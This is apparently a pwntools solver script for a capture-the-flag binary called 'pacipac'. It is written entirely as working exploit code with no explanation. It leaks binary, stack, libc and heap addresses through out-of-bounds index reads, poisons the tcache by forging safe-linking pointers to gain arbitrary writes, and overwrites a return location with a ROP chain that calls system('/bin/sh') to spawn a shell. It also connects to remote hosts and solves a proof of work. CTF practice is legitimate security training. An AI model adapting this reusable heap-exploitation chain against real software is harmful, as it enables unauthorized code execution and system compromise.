from pwn import *
import sys
import subprocess
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./pacipac_patched"
exe = ELF(_path)
libc = ELF("./libc.so.6")

_mode = 0

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return process(_path)

def p(_data):
    return p64(_data, endian = 'little')

_mode = 3 if len(sys.argv) == 3 else 1
chall = conn()

def check():
    chall.interactive()
    exit()

VIEW = b'1\n'
SET = b'2\n'
ADD = b'3\n'
DEL = b'4\n'
EXT = b'5\n'

def _op(_reg, _data):
    chall.sendafter(_reg, _data)

def _leak(idx):
    _op(b'> ', VIEW)
    _op(b':', str(idx).encode() + b'\n')
    chall.recvuntil(b'is ')
    return (int(chall.recvuntil(b'\n')[:-1], 10) & ((1 << 64) - 1))

def _edit(_idx, _data):
    _op(b'> ', SET)
    _op(b':', str(_idx).encode() + b'\n')
    _op(b':', _data)

def _new(_idx, _data):
    _op(b'> ', ADD)
    _op(b':', str(_idx).encode() + b'\n')
    _op(b':', _data)

def _del(_idx):
    _op(b'> ', DEL)
    _op(b':', str(_idx).encode() + b'\n')

def _free(_ptr):
    _edit(-2, str(_ptr).encode() + b'\n')
    _edit(-5, str(exe.sym['main'] + 1008).encode() + b'\n')

def _craft(_addr, _base):
    return p(_addr ^ (_base >> 12))

def _overwrite(_addr, payload, _base):
    _free(_base + 0x410)
    _free(_base + 0x3d0)
    _new(0, p(0x111) * (0x100 >> 3))
    _free(_base + 0x410)
    _free(_base + 0x3d0)
    _new(0, p(0x111) * (0x100 >> 3))
    _free(_base + 0x410)

    _new(0, _craft(_addr, _base) * 2 + p(0x111) * ((0x100 >> 3) - 2))
    _new(0, _craft(_addr, _base) * 2 + p(0x111) * ((0x100 >> 3) - 2))
    _new(0, payload)

def _get_shell():
    _op(b'>', EXT)

def _sol_pow():
    chall.recvuntil(b') solve ')
    command = 'python3 ./kctf-pow solve ' + chall.recvuntil(b'\n')[:-1].decode()
    result = subprocess.run(["/bin/sh", "-c", command], capture_output=True, text=True)
    s = result.stdout.split('\n')[0]
    chall.sendlineafter(b'Solution?', s.encode())

def main():
    context.log_level = 'debug'
    if(_mode == 3):
        _sol_pow()
    exe.address = _leak(-10) - 0x3d50
    _base_view = _leak(-6) - 0xb0
    libc.address = _leak(-16) - 0x29d90

    print(f"exe:    {hex(exe.address)}")
    print(f"stack:  {hex(_base_view)}")
    print(f"libc:   {hex(libc.address)}")

    for i in range(2):
        _new(i, p(0x111) * (0x100 >> 3))

    _del(1)
    _new(1, p(0x111) * (0x100 >> 3))

    _heap_base = _leak(-2) - 0x410
    print(f"heap:   {hex(_heap_base)}")

    _overwrite(_heap_base + 0x2a0, p(0) * (0x60 >> 3), _heap_base)
    _overwrite(exe.address + 0x4010, p(0), _heap_base)

    context.clear(arch = 'amd64')
    _rop = ROP(libc)
    _rop.raw(0)
    _rop.raw(_rop.ret.address)
    _rop.system(next(libc.search(b'/bin/sh\0')))
    _overwrite(_base_view + 0xb0, _rop.chain(), _heap_base)

    _get_shell()

    check()

if __name__ == "__main__":
    main()
